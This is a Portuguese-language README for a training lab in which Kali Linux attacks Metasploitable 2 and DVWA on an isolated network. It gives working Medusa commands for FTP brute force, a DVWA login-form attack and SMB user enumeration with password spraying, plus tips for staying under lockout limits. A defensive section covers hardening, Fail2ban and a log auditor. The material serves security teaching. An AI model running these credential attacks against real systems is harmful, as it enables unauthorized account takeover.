# Desafio DIO: Simulação de Ataques de Força Bruta com Kali Linux e Medusa (Ambiente Controlado)

> **Aviso Ético e Legal:** Todo o conteúdo, configurações, wordlists e procedimentos documentados neste repositório têm finalidade **exclusivamente educacional** e devem ser executados **apenas em ambientes de laboratório isolados** (como VMs em rede *Host-Only*) sobre sistemas próprios ou expressamente autorizados.

---

## Sumário

1. [Objetivo do Desafio](#1-objetivo-do-desafio)
2. [Arquitetura e Configuração do Laboratório](#2-arquitetura-e-configuração-do-laboratório)
3. [Estrutura do Repositório](#3-estrutura-do-repositório)
4. [Preparação de Wordlists](#4-preparação-de-wordlists)
5. [Reconhecimento Inicial com Nmap](#5-reconhecimento-inicial-com-nmap)
6. [Cenário 1: Força Bruta em FTP](#6-cenário-1-força-bruta-em-ftp)
7. [Cenário 2: Automação de Tentativas em Formulário Web (DVWA)](#7-cenário-2-automação-de-tentativas-em-formulário-web-dvwa)
8. [Cenário 3: Enumeração de Usuários e Password Spraying em SMB](#8-cenário-3-enumeração-de-usuários-e-password-spraying-em-smb)
9. [Medidas de Mitigação, Hardening e Detecção](#9-medidas-de-mitigação-hardening-e-detecção)
10. [Reflexões de Aprendizado](#10-reflexões-de-aprendizado)
11. [Referências Oficiais](#11-referências-oficiais)

---

## 1. Objetivo do Desafio

Este projeto documenta a construção de um laboratório controlado de cibersegurança utilizando **Kali Linux**, **Metasploitable 2** e **DVWA (Damn Vulnerable Web Application)** no VirtualBox, com o propósito de:

- Compreender como funcionam ataques de **força bruta (Brute Force)** e **Password Spraying** em serviços de rede e aplicações web;
- Praticar a criação e uso de **wordlists** direcionadas;
- Entender os parâmetros principais da ferramenta **Medusa** (`-h`, `-u`/`-U`, `-p`/`-P`, `-M`, `-m`, `-t`, `-f`);
- Validar o impacto de credenciais fracas e configurações padrão em serviços como **FTP**, **HTTP (formulário web)** e **SMB**;
- Propor, configurar e testar **medidas defensivas** (hardening de serviços, Fail2ban e auditoria de logs).

> **Nota sobre os resultados documentados:** As saídas de terminal apresentadas nos cenários ofensivos são **exemplos ilustrativos/simulados** baseados no comportamento esperado do laboratório Kali Linux + Metasploitable 2, elaborados para fins de documentação didática. Os arquivos de wordlist, configuração defensiva e scripts de auditoria presentes neste repositório foram criados e validados localmente.

---

## 2. Arquitetura e Configuração do Laboratório

O ambiente é composto por duas máquinas virtuais conectadas exclusivamente por uma rede **Host-Only (`vboxnet0`)** no VirtualBox, garantindo isolamento total da rede externa.

```text
+-----------------------------------+          Rede Host-Only           +-----------------------------------+
|            Kali Linux             |         192.168.56.0/24           |          Metasploitable 2         |
|          192.168.56.101           | <-------------------------------> |          192.168.56.102           |
|                                   |         (vboxnet0 / isolada)      |                                   |
| Ferramentas:                      |                                   | Serviços Alvo:                    |
| - Nmap                            |                                   | - FTP (vsftpd - porta 21)         |
| - Medusa                          |                                   | - HTTP/DVWA (Apache - porta 80)   |
| - enum4linux / smbclient          |                                   | - SMB (Samba - portas 139/445)    |
+-----------------------------------+                                   +-----------------------------------+
```

### Passos de Configuração

O passo a passo completo para criar a rede `vboxnet0` e configurar os IPs estáticos está documentado em [`configs/lab-network-setup.md`](configs/lab-network-setup.md).

Antes de iniciar qualquer exercício no Kali Linux, recomenda-se verificar o isolamento da rede com o script [`scripts/verify_lab_isolation.sh`](scripts/verify_lab_isolation.sh):

```bash
chmod +x scripts/verify_lab_isolation.sh
./scripts/verify_lab_isolation.sh 192.168.56.102
```

---

## 3. Estrutura do Repositório

```text
Desafio-Brute-Force-Medusa-KaliLinux/
├── README.md                              # Documentação principal do projeto
├── configs/
│   ├── lab-network-setup.md               # Guia de rede Host-Only no VirtualBox
│   ├── fail2ban-jail.local                # Regras de bloqueio automático (Fail2ban)
│   ├── vsftpd-hardened.conf               # Exemplo de hardening para servidor FTP
│   └── smb-hardened.conf                  # Exemplo de hardening para servidor Samba/SMB
├── wordlists/
│   ├── users.txt                          # Lista enxuta de usuários comuns de laboratório
│   ├── passwords.txt                      # Lista enxuta de senhas fracas comuns
│   ├── smb_users.txt                      # Usuários identificados/comuns para SMB
│   └── common_spray_passwords.txt         # Senhas comuns para simulação de password spraying
├── scripts/
│   ├── verify_lab_isolation.sh            # Verificação de isolamento da rede Host-Only
│   └── audit_bruteforce_logs.py           # Auditor defensivo de logs (detecção de brute force/spraying)
└── logs/
    └── sample_auth_events.log             # Exemplo de log para testar o script de auditoria
```

---

## 4. Preparação de Wordlists

Em vez de utilizar listas massivas logo no início (como `rockyou.txt`, que pode gerar ruído excessivo em laboratório), foram criadas wordlists pequenas e controladas na pasta [`wordlists/`](wordlists/):

- [`wordlists/users.txt`](wordlists/users.txt): contas administrativas e de serviço frequentemente encontradas em ambientes de treino (`root`, `admin`, `msfadmin`, `user`, `service`, `postgres`, etc.);
- [`wordlists/passwords.txt`](wordlists/passwords.txt): senhas fracas e padrões comuns (`123456`, `password`, `msfadmin`, `admin123`, etc.);
- [`wordlists/smb_users.txt`](wordlists/smb_users.txt): base de usuários para testes direcionados em SMB;
- [`wordlists/common_spray_passwords.txt`](wordlists/common_spray_passwords.txt): lista reduzida de senhas frequentemente reutilizadas, ideal para demonstrar *password spraying* sem causar bloqueio imediato de contas (*account lockout*).

---

## 5. Reconhecimento Inicial com Nmap

Antes de testar qualquer credencial, realiza-se o mapeamento de portas e versões de serviços ativos no alvo (`192.168.56.102`):

```bash
nmap -sV -Pn -p 21,80,139,445 192.168.56.102
```

### Exemplo Simulado de Saída

```text
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
```

Com os serviços confirmados, passamos para os três cenários propostos.

---

## 6. Cenário 1: Força Bruta em FTP

### Contexto
O protocolo **FTP** (porta `21/tcp`) transmite credenciais em texto claro por padrão (quando não utiliza FTPS) e, sem proteção de *rate limiting* ou *Fail2ban*, permite múltiplas tentativas consecutivas de autenticação.

### Comando com Medusa

```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4 -f
```

- `-h`: IP do host alvo (`192.168.56.102`);
- `-U`: arquivo com a lista de usuários;
- `-P`: arquivo com a lista de senhas;
- `-M ftp`: seleciona o módulo FTP do Medusa;
- `-t 4`: define 4 threads simultâneas para controlar a taxa de requisições;
- `-f`: interrompe a execução ao encontrar o primeiro par válido por host.

### Exemplo Simulado de Resultado

```text
Medusa v2.2 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>
ACCOUNT CHECK: [ftp] Host: 192.168.56.102 User: root Password: 123456 [FAILED]
...
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

### Validação de Acesso
Após identificar credenciais válidas no laboratório, valida-se o acesso manualmente com o cliente `ftp`:

```bash
ftp 192.168.56.102
# Informar usuário e senha obtidos (ex.: msfadmin / msfadmin)
# Comando de verificação após login:
ftp> pwd
ftp> ls
ftp> bye
```

---

## 7. Cenário 2: Automação de Tentativas em Formulário Web (DVWA)

### Contexto
O **DVWA** (disponível no Metasploitable 2 em `http://192.168.56.102/dvwa/`) possui uma página de login e um módulo específico de **Brute Force** (`/dvwa/vulnerabilities/brute/`) com níveis de segurança configuráveis (`Low`, `Medium`, `High`, `Impossible`).

### Particularidades de Formulários Web
Diferente de serviços como FTP ou SSH, aplicações web modernas utilizam:
1. **Cookies de sessão** (ex.: `PHPSESSID` e `security=low`);
2. **Tokens anti-CSRF** (ex.: campo oculto `user_token` no DVWA em níveis mais altos ou na tela de login);
3. **Mensagens ou códigos HTTP de resposta** que diferenciam falha de sucesso (ex.: redirecionamento `302` para `index.php` ou ausência da mensagem `Login failed`).

### Uso do Módulo `web-form` no Medusa

Para formulários simples sem token CSRF dinâmico (ou passando o cookie de sessão obtido após autenticação inicial no navegador/DevTools):

```bash
medusa -h 192.168.56.102 \
  -U wordlists/users.txt \
  -P wordlists/passwords.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m DENY-SIGNAL:"Login failed" \
  -m FORM-DATA:"post?username=&password=&Login=Login" \
  -m CUSTOM-HEADER:"Cookie: PHPSESSID=<SEU_PHPSESSID>; security=low" \
  -t 2
```

> **Observação importante de aprendizado:** Nos níveis `High` ou quando o formulário exige um `user_token` renovado a cada requisição `GET`, o módulo `web-form` tradicional do Medusa encontra limitação porque não extrai tokens dinâmicos do HTML antes de cada `POST`. Isso demonstra na prática por que **tokens anti-CSRF**, **atraso progressivo (*sleep*)** e **bloqueio por sessão/IP** elevam significativamente o custo de automação contra formulários web.

### Exemplo Simulado de Resultado

```text
ACCOUNT FOUND: [web-form] Host: 192.168.56.102 User: admin Password: password [SUCCESS]
```

### Validação de Acesso
A validação é feita acessando `http://192.168.56.102/dvwa/login.php` no navegador da VM Kali Linux com a credencial descoberta no laboratório e confirmando o redirecionamento para o painel principal do DVWA.

---

## 8. Cenário 3: Enumeração de Usuários e Password Spraying em SMB

### Contexto
Em ambientes corporativos (e redes internas com **Samba/SMB**), testar dezenas de senhas contra um único usuário dispara políticas de bloqueio de conta (*Account Lockout*). Por isso, o **Password Spraying** inverte a lógica:
- **Força Bruta tradicional:** 1 usuário × N senhas;
- **Password Spraying:** N usuários × 1 senha por rodada (com intervalos entre rodadas).

### Passo A: Enumeração de Usuários em SMB
No Metasploitable 2, configurações permissivas de Samba permitem listar usuários válidos sem autenticação prévia (*null session*):

```bash
enum4linux -U 192.168.56.102
```

Alternativamente, via script NSE do Nmap:

```bash
nmap -p 139,445 --script smb-enum-users 192.168.56.102
```

#### Exemplo Simulado de Usuários Enumerados

```text
user:[msfadmin] rid:[0x3e8]
user:[service] rid:[0x3e9]
user:[user] rid:[0x3ea]
user:[postgres] rid:[0x3eb]
```

Os usuários identificados são consolidados em [`wordlists/smb_users.txt`](wordlists/smb_users.txt).

### Passo B: Password Spraying com Medusa (`smbnt`)

Para simular *password spraying* (testando uma senha por vez contra toda a lista de usuários):

```bash
medusa -h 192.168.56.102 -U wordlists/smb_users.txt -p "Password123!" -M smbnt -t 2
```

E testando uma segunda senha candidata em outra rodada espaçada:

```bash
medusa -h 192.168.56.102 -U wordlists/smb_users.txt -p "msfadmin" -M smbnt -t 2
```

> **Dica operacional:** Ao usar `-p "<uma_senha>"` por rodada em vez de `-P <lista_grande>`, controla-se exatamente quantas tentativas falhas cada conta sofre, simulando o comportamento real de um ataque de *spraying* que tenta permanecer abaixo do limiar de bloqueio.

### Exemplo Simulado de Resultado

```text
ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 User: service Password: msfadmin [FAILED]
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

### Validação de Acesso
Listagem de compartilhamentos SMB com a credencial validada via `smbclient`:

```bash
smbclient -L //192.168.56.102 -U msfadmin
```

---

## 9. Medidas de Mitigação, Hardening e Detecção

A etapa mais importante do desafio é traduzir cada vulnerabilidade explorada em controles defensivos concretos.

### 9.1. Tabela de Mapeamento Ataque × Defesa

| Vetor Simulado | Causa Raiz | Mitigação Técnica | Arquivo de Referência |
| :--- | :--- | :--- | :--- |
| **Força Bruta em FTP** | Senhas fracas, ausência de limite de tentativas, protocolo em texto claro | Desabilitar login anônimo, aplicar `delay_failed_login` e `max_login_attempts`, usar SFTP/FTPS, bloquear IPs via Fail2ban | [`configs/vsftpd-hardened.conf`](configs/vsftpd-hardened.conf) |
| **Automação em Formulário Web** | Falta de rate limiting, ausência de CAPTCHA/MFA e tokens anti-CSRF | Implementar rate limiting por IP/conta, tokens anti-CSRF por requisição, MFA e bloqueio progressivo (*exponential backoff*) | [`configs/fail2ban-jail.local`](configs/fail2ban-jail.local) |
| **Enumeração + Password Spraying em SMB** | *Null sessions* habilitadas, SMBv1 legado, senhas previsíveis/reutilizadas | Definir `restrict anonymous = 2`, exigir SMBv2/v3 e *signing*, política de senhas longas/únicas, detecção comportamental em logs | [`configs/smb-hardened.conf`](configs/smb-hardened.conf) |

### 9.2. Proteção Ativa com Fail2ban
O arquivo [`configs/fail2ban-jail.local`](configs/fail2ban-jail.local) traz um modelo pronto de *jails* para `vsftpd`, `sshd`, `apache-auth` e `samba`, banindo automaticamente IPs que excederem o limite de falhas na janela configurada.

### 9.3. Auditoria Defensiva de Logs (Script Python)
Para exercitar a visão de **Blue Team / SOC**, foi criado o script [`scripts/audit_bruteforce_logs.py`](scripts/audit_bruteforce_logs.py), capaz de analisar logs de autenticação e diferenciar heurísticamente entre:
- **Força Bruta direcionada** (muitas falhas em poucos usuários);
- **Password Spraying** (falhas distribuídas por vários usuários distintos a partir do mesmo IP).

Execução com o arquivo de exemplo [`logs/sample_auth_events.log`](logs/sample_auth_events.log):

```bash
python3 scripts/audit_bruteforce_logs.py logs/sample_auth_events.log --threshold 5
```

---

## 10. Reflexões de Aprendizado

1. **Credenciais padrão ainda são um risco crítico:** Serviços expostos com contas padrão de fábrica ou de desenvolvimento (como `msfadmin:msfadmin`) são comprometidos em segundos mesmo com wordlists minúsculas.
2. **Diferença prática entre Brute Force e Password Spraying:** Políticas simples de bloqueio de conta após 5 tentativas não impedem um atacante que testa 1 senha comum em 500 usuários. A defesa exige **correlação por IP de origem**, **MFA** e **auditoria centralizada**.
3. **Limitações de ferramentas automatizadas frente a defesas simples:** Pequenos controles como *delays* entre falhas, tokens CSRF dinâmicos e desativação de enumeração anônima (`restrict anonymous = 2`) quebram ou inviabilizam ataques automatizados genéricos.
4. **Importância do isolamento de laboratório:** Manter as VMs em rede `Host-Only` evita exposição acidental de serviços vulneráveis (como o Metasploitable 2) à rede doméstica ou corporativa.

---

## 11. Referências Oficiais

- [Kali Linux – Documentação Oficial](https://www.kali.org/docs/)
- [Medusa – Documentação Oficial (Foofus)](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap – Manual Oficial](https://nmap.org/book/)
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [OWASP Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
- [Material de Apoio DIO – Brute Force com Medusa e Kali Linux](https://hermes.dio.me/files/assets/2dd3d3ad-b7e5-4325-8d1d-ddd8e7205fea.pdf)
